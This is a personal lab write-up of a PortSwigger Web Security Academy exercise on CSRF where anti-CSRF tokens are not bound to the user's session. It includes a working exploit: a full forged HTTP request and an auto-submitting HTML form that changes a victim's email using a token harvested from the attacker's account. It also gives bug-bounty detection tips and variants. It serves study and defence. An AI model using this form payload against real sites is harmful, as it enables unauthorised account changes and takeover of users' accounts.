# LAB: CSRF where token is not tied to user session

|                             |                                                                                                                                 |
| --------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| **Topic**                   | Cross-site request forgery (CSRF)                                                                                              |
| **Difficulty**              | Practitioner                                                                                                                   |
| **Date**                    | 2026-12-03                                                                                                                     |
| **Time**                    |                                                                                                                                 |
| **Solved without solution** | yes                                                                                                                             |
| **Link**                    | [lab-token-not-tied-to-user-session](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session) |

## 1. Objective

Exploit a logical flaw in an application's anti-CSRF implementation where the server validates that a CSRF token exists within its global pool of valid tokens, but fails to verify whether the submitted token is specifically bound to the session of the user making the request.

## 2. Surface

- State-changing endpoint: Email change functionality (`POST /my-account/change-email`).
- Defensive controls: Mandatory anti-CSRF token parameter (`csrf`) verified on `POST` requests.
- Flaw context: Global token validation mechanism that checks if a token is valid without confirming session ownership (token-to-session mapping is missing).

## 3. Hypothesis

If the server validates that an anti-CSRF token belongs to a pool of active, valid tokens but does not check if the token matches the current user's session cookie, an attacker can obtain a valid CSRF token from their own account session and inject it into a forged cross-site request targeting a victim user.

## 4. Payload that worked
Request
```http
POST /my-account/change-email HTTP/2
Host: <host>.web-security-academy.net
Cookie: session=sess
Content-Length: 67
Cache-Control: max-age=0
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: https://exploit-0a2c008d04d835ca80e802bf010400b8.exploit-server.net
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
Referer: https://exploit-0a2c008d04d835ca80e802bf010400b8.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i

email=pwned%40normal-user.net&csrf=REfreshedtoken
---
<html>
<body>
<form method="POST" action="https://<host>.web-security-academy.net:443/my-account/change-email">
  <input type="hidden" name="email" value="pwned@normal-user.net">
  <input type="hidden" name="csrf" value="REfreshedtoken">
</form>
</body>
<script>
  document.forms[0].submit();
</script>
</html>
```
Response
```http
HTTP/2 302 Found
Location: /my-account?id=carlos
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

## 5. Why it works

1. **Absence of Session-to-Token Binding:** The server-side application validates that the submitted `csrf` token exists within its global pool of active, valid tokens, but fails to check whether the token was issued to the session ID attached to the request (`Cookie: session=...`).
2. **Global Token Pool Acceptance:** Because any active, unused token in the server's database is accepted regardless of session identity, a freshly generated token harvested from an attacker-controlled session satisfies the server's validation check when submitted alongside a victim's session cookie.
3. **Single-Use Harvesting Workflow:** Fetching a new, unconsumed CSRF token (via page refresh or request interception on an attacker account) provides a valid single-use token that can be embedded directly into a cross-site form payload targeting a victim.

## 6. What I tried that failed

- Reusing a previously consumed CSRF token from a prior request failed because the server properly invalidated used tokens, returning a `403 Forbidden` response due to single-use token enforcement.
- Submitting an arbitrary, randomly generated string (e.g., `csrf=invalid`) failed because the token did not exist in the server's active token store.
  
## 7. In a real target (bounty translation)

- Where it shows up: Applications using centralized anti-CSRF token stores or cache layers (e.g., Redis/Memcached) that validate token existence globally rather than mapping tokens to specific user session IDs.
- Quick detection: Intercepting a state-changing request for User A, replacing User A's `csrf` token parameter with a valid token generated from User B's session, and checking if the request succeeds under User A's session.
- Impact: Complete CSRF defense bypass, allowing attackers to execute unauthorized state-changing operations against any victim by supplying single-use or active pool tokens from an attacker-controlled session.
- In the report: Document the missing session-to-token binding, demonstrate cross-session token acceptance, and recommend binding generated CSRF tokens strictly to the user's server-side session structure.

## 8. Bypass / variants noticed

- Pre-fetching valid tokens dynamically via cross-origin requests when CORS configurations incorrectly allow read access (`Access-Control-Allow-Origin: *` with credentials) to token-generating endpoints.
- Exploiting race conditions in token pool validation if the server fails to lock or immediately mark tokens as consumed upon receiving concurrent requests.
  
## 9. Takeaway

Anti-CSRF tokens must be uniquely generated for and strictly bound to the specific user session executing the request. Verifying that a token is valid within a global application context is insufficient if any valid token can be reused across different user sessions.
